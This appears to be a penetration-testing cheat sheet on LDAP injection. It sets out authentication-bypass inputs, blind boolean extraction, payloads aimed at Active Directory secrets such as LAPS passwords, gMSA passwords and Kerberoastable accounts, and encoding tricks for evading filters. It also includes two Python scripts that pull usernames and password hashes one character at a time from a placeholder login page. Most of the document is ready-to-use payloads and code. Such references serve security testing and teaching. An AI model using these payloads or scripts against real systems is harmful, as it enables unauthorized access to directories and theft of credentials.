# LDAP Injection

## Summary

LDAP (Lightweight Directory Access Protocol) Injection is an attack that exploits web applications that construct LDAP statements from user-supplied input. When an application fails to properly sanitize user input, it is possible to modify LDAP statements to retrieve, modify, or delete directory data. LDAP is commonly used for authentication and directory lookups in enterprise environments, especially those using Active Directory.

## Tools

| Tool | Description |
|------|-------------|
| [ldapsearch](https://linux.die.net/man/1/ldapsearch) | Command-line LDAP search utility |
| [Burp Suite](https://portswigger.net/burp) | Intercept and modify LDAP-bound requests |
| [OWASP ZAP](https://www.zaproxy.org/) | Automated LDAP injection scanning |
| [ldapdomaindump](https://github.com/dirkjanm/ldapdomaindump) | Active Directory information dumper via LDAP |
| [windapsearch](https://github.com/ropnop/windapsearch) | Python script for enumerating AD via LDAP |
| [go-windapsearch](https://github.com/ropnop/go-windapsearch) | Go rewrite of windapsearch |
| [ldap_shell](https://github.com/PShlyundin/ldap_shell) | LDAP interactive shell for AD exploitation |

## LDAP Filter Syntax

LDAP search filters use Polish (prefix) notation:

```
(attribute=value)          Simple equality
(attribute=val*)           Substring / wildcard
(attribute>=value)         Greater-than-or-equal
(attribute<=value)         Less-than-or-equal
(attribute=*)              Presence (attribute exists)
(&(filter1)(filter2))      AND
(|(filter1)(filter2))      OR
(!(filter))                NOT
```

Common search filter patterns in applications:

```
# Authentication
(&(uid=USER_INPUT)(userPassword=PASS_INPUT))

# User lookup
(uid=USER_INPUT)

# Group membership
(&(objectClass=group)(cn=GROUP_INPUT))

# Email search
(mail=EMAIL_INPUT)
```

## Authentication Bypass

### Basic Authentication Bypass

If the application uses a filter like `(&(uid=USER)(userPassword=PASS))`:

```
# Input in username field — closes the uid filter, adds always-true condition
Username: *
Password: *

# Resulting filter: (&(uid=*)(userPassword=*))
# Matches any entry with uid and userPassword attributes
```

```
# Input that bypasses password check using OR
Username: admin)(|(uid=*
Password: anything

# Resulting filter: (&(uid=admin)(|(uid=*)(userPassword=anything)))
# The OR makes uid=* always true, password is ignored
```

```
# Null password bypass
Username: admin)(&)
Password: anything

# Resulting filter: (&(uid=admin)(&)(userPassword=anything))
# (&) is LDAP TRUE — always evaluates to true
```

### Comment-Based Truncation

Some LDAP implementations support null bytes as terminators:

```
# Null byte to truncate the filter
Username: admin)%00
Password: anything

# Server processes: (&(uid=admin)\x00)(userPassword=anything))
# Everything after the null byte is ignored
```

### Wildcard Authentication

```
# Wildcard in username
Username: *
Password: *

# If the server returns a result, authentication may succeed
# because * matches all entries
```

### OR-Based Bypass

```
# Inject OR to match any user
Username: *)(|(objectClass=*
Password: anything

# Resulting: (&(uid=*)(|(objectClass=*)(userPassword=anything)))
# Matches all objects in the directory
```

## Blind LDAP Injection

### Boolean-Based Extraction

Extract attribute values character by character using wildcards:

```python
#!/usr/bin/env python3
"""Blind LDAP injection - extract attribute values character by character."""

import requests
import string

URL = "http://target.com/login"
CHARSET = string.ascii_lowercase + string.digits + string.punctuation
TRUE_INDICATOR = "Welcome"  # Response text when login succeeds

def extract_value(attribute, known_prefix=""):
    """Extract an LDAP attribute value character by character."""
    value = known_prefix
    while True:
        found = False
        for char in CHARSET:
            # Inject into the filter to test: (attribute=value_so_far + char + *)
            payload = f"admin)({attribute}={value}{char}*"
            resp = requests.post(URL, data={
                "username": payload,
                "password": "anything"
            })
            if TRUE_INDICATOR in resp.text:
                value += char
                print(f"[+] Found so far: {value}")
                found = True
                break
        if not found:
            break
    return value

# Extract usernames
print("[*] Extracting uid values...")
for c in string.ascii_lowercase:
    payload = f"{c}*"
    resp = requests.post(URL, data={"username": payload, "password": "*"})
    if TRUE_INDICATOR in resp.text:
        uid = extract_value("uid", c)
        print(f"[+] Found uid: {uid}")

# Extract password hashes
print("[*] Extracting userPassword for admin...")
password = extract_value("userPassword")
print(f"[+] admin password hash: {password}")

# Extract other attributes
for attr in ["mail", "description", "telephoneNumber", "sn", "cn"]:
    val = extract_value(attr)
    if val:
        print(f"[+] {attr}: {val}")
```

### Extracting Attribute Names

Discover which attributes exist:

```
# Test if an attribute exists on the entry
admin)(ATTRIBUTE_NAME=*

# Common attributes to check:
uid, cn, sn, givenName, mail, userPassword, description,
telephoneNumber, title, department, manager, memberOf,
homeDirectory, loginShell, uidNumber, gidNumber,
objectClass, distinguishedName, sAMAccountName,
userPrincipalName, servicePrincipalName, adminCount
```

### Length Detection

Determine attribute value length:

```python
def detect_length(attribute, max_len=64):
    """Detect the length of an attribute value using wildcards."""
    for length in range(1, max_len + 1):
        # Construct a pattern of exactly `length` wildcard characters
        # Using substring matching: value has at least `length` chars
        payload = "admin)(" + attribute + "=" + "?" * length + ")"
        # ... but LDAP doesn't support ? — use character-by-character approach instead

    # Alternative: binary search using >= and <= comparisons
    # (works for numeric or sortable attributes)
    pass
```

## AND / OR Injection

### AND Injection

When the application uses an AND filter:

```
# Original filter: (&(objectClass=user)(uid=INPUT))

# Inject additional conditions
Input: admin)(objectClass=*
Result: (&(objectClass=user)(uid=admin)(objectClass=*))
# Returns the admin user — extra condition is always true

Input: *)(uid=*)(&(uid=*
Result: (&(objectClass=user)(uid=*)(uid=*)(&(uid=*)))
# Returns all users
```

### OR Injection

When the application uses an OR filter:

```
# Original filter: (|(uid=INPUT)(mail=INPUT))

# Inject to match everything
Input: *)(objectClass=*
Result: (|(uid=*)(objectClass=*)(mail=*)(objectClass=*))
# Returns all directory objects
```

## Wildcard Exploitation

### Data Enumeration via Wildcards

```
# Enumerate usernames starting with each letter
a*    → matches alice, admin, ...
b*    → matches bob, ...
ad*   → matches admin, ...
adm*  → matches admin, ...

# Enumerate email domains
*@company.com    → all company emails
*@*              → all entries with email
```

### Substring Matching

```
# Find entries with specific substrings
*admin*          → any uid containing "admin"
*test*           → any uid containing "test"
*service*        → service accounts
```

## LDAP Injection in Search Filters

### Object Class Enumeration

```
# Inject to discover object classes
*)(objectClass=person
*)(objectClass=computer
*)(objectClass=group
*)(objectClass=organizationalUnit
*)(objectClass=domain
*)(objectClass=trustedDomain
*)(objectClass=msFVE-RecoveryInformation
```

### Extracting Sensitive Attributes

```
# Active Directory specific attributes
*)(userPassword=*          # Password hashes
*)(unicodePwd=*            # AD Unicode password
*)(unixUserPassword=*      # Unix password
*)(msDS-ManagedPassword=*  # gMSA password
*)(ms-Mcs-AdmPwd=*         # LAPS password
*)(adminCount=1            # Admin accounts
*)(servicePrincipalName=*  # Kerberoastable accounts
*)(userAccountControl=66048 # Accounts with DONT_EXPIRE_PASSWORD
```

### Group Membership Extraction

```
# Find members of specific groups
*)(memberOf=CN=Domain Admins,CN=Users,DC=corp,DC=local
*)(memberOf=CN=Enterprise Admins,CN=Users,DC=corp,DC=local
*)(memberOf=CN=Schema Admins,CN=Users,DC=corp,DC=local
*)(memberOf=CN=Backup Operators,CN=Builtin,DC=corp,DC=local
```

## LDAP Injection in Active Directory

### Kerberoastable Account Discovery

```
# Find accounts with SPNs (Kerberoastable)
*)(servicePrincipalName=*

# Find accounts with SPNs that are not disabled
*)((&(servicePrincipalName=*)(!(userAccountControl:1.2.840.113556.1.4.803:=2)))
```

### LAPS Password Extraction

```
# If the application has read access to LAPS attributes
*)(ms-Mcs-AdmPwd=*
*)(ms-Mcs-AdmPwdExpirationTime=*

# Blind extraction of LAPS password
# Character-by-character using boolean-based approach
*)(ms-Mcs-AdmPwd=a*
*)(ms-Mcs-AdmPwd=b*
...
```

### Distinguished Name Extraction

```
# Extract the base DN structure
*)(distinguishedName=*DC=*
*)(distinguishedName=*OU=*
*)(distinguishedName=*CN=*
```

### Trust Relationship Discovery

```
# Find trusted domains
*)(objectClass=trustedDomain
*)(trustDirection=*
*)(trustType=*
*)(trustAttributes=*
```

## Exploitation Payloads by Context

### Login Form (username field)

```
*                                    # Match all
admin*                               # Match admin prefix
*)(uid=*))(|(uid=*                   # Always true
admin)(&))                           # LDAP TRUE bypass
admin)(|(password=*                  # OR bypass
*)(&                                 # Wildcard + truncation
admin)(!(&(1=0                       # NOT FALSE = TRUE
```

### Search/Lookup Form

```
*)(objectClass=*                     # Return all objects
*)(|(objectClass=person)(objectClass=computer))  # Users and computers
*))%00                               # Null byte truncation
*)(userPassword=*                    # Find entries with passwords
```

### URL Parameter Injection

```
# GET parameter injection
?user=*)(uid=*))(|(uid=*
?search=*%29%28objectClass=*         # URL-encoded
?name=admin%29%28%7C%28uid%3D%2A     # Double URL-encoded
```

## Automation Script

```python
#!/usr/bin/env python3
"""LDAP injection scanner and data extractor."""

import requests
import string
import sys

class LDAPInjector:
    def __init__(self, url, param, method="POST", true_indicator="", false_indicator=""):
        self.url = url
        self.param = param
        self.method = method
        self.true_indicator = true_indicator
        self.false_indicator = false_indicator
        self.charset = string.ascii_letters + string.digits + "_.@-+=$#!^~"

    def test_injection(self, payload):
        """Send a payload and determine boolean result."""
        data = {self.param: payload}
        if self.method.upper() == "POST":
            resp = requests.post(self.url, data=data)
        else:
            resp = requests.get(self.url, params=data)

        if self.true_indicator:
            return self.true_indicator in resp.text
        elif self.false_indicator:
            return self.false_indicator not in resp.text
        return False

    def extract_attribute(self, base_payload, attribute):
        """Extract an attribute value using blind injection."""
        value = ""
        while True:
            found = False
            for c in self.charset:
                payload = base_payload.replace("ATTR", attribute).replace("VAL", value + c)
                if self.test_injection(payload):
                    value += c
                    found = True
                    break
            if not found:
                break
        return value

    def enumerate_users(self, prefix_payload):
        """Enumerate usernames starting with each letter."""
        users = []
        for c in string.ascii_lowercase:
            payload = prefix_payload.replace("CHAR", c)
            if self.test_injection(payload):
                uid = self.extract_attribute(
                    "CHAR*)(uid=VAL*",
                    "uid"
                )
                users.append(uid)
        return users

if __name__ == "__main__":
    injector = LDAPInjector(
        url="http://target.com/login",
        param="username",
        method="POST",
        true_indicator="Welcome"
    )

    # Test basic injection
    if injector.test_injection("*"):
        print("[+] LDAP injection confirmed — wildcard accepted")

    # Enumerate users
    users = injector.enumerate_users("CHAR*")
    for u in users:
        print(f"[+] User: {u}")
```

## Defense Evasion

### Encoding Bypasses

```
# URL encoding
%2a = *
%28 = (
%29 = )
%26 = &
%7c = |
%21 = !
%00 = null byte

# Double URL encoding
%252a = * (after double decode)
%2528 = (
%2529 = )

# Unicode / UTF-8
\2a = * (LDAP escaped)
\28 = (
\29 = )
\5c = \
\00 = null
```

### Filter Evasion

```
# Spaces and formatting
( uid = admin )           # Extra spaces (some parsers accept)
(uid =admin)              # Space before value

# Case variation (attribute names are case-insensitive in LDAP)
(UID=admin)
(Uid=admin)
(uId=admin)

# OID-based attribute names (bypass keyword filters)
(0.9.2342.19200300.100.1.1=admin)    # OID for uid
(2.5.4.3=admin)                       # OID for cn
(2.5.4.35=*)                          # OID for userPassword
```

## References

- [OWASP LDAP Injection](https://owasp.org/www-community/attacks/LDAP_Injection)
- [OWASP Testing for LDAP Injection](https://owasp.org/www-project-web-security-testing-guide/latest/4-Web_Application_Security_Testing/07-Input_Validation_Testing/06-Testing_for_LDAP_Injection)
- [PayloadsAllTheThings - LDAP Injection](https://github.com/swisskyrepo/PayloadsAllTheThings/tree/master/LDAP%20Injection)
- [HackTricks - LDAP Injection](https://book.hacktricks.wiki/en/pentesting-web/ldap-injection.html)
- [RFC 4515 - LDAP String Representation of Search Filters](https://datatracker.ietf.org/doc/html/rfc4515)
- [Blind LDAP Injection Research - Blackhat](https://www.blackhat.com/presentations/bh-europe-08/Alonso-Parada/Whitepaper/bh-eu-08-alonso-parada-WP.pdf)
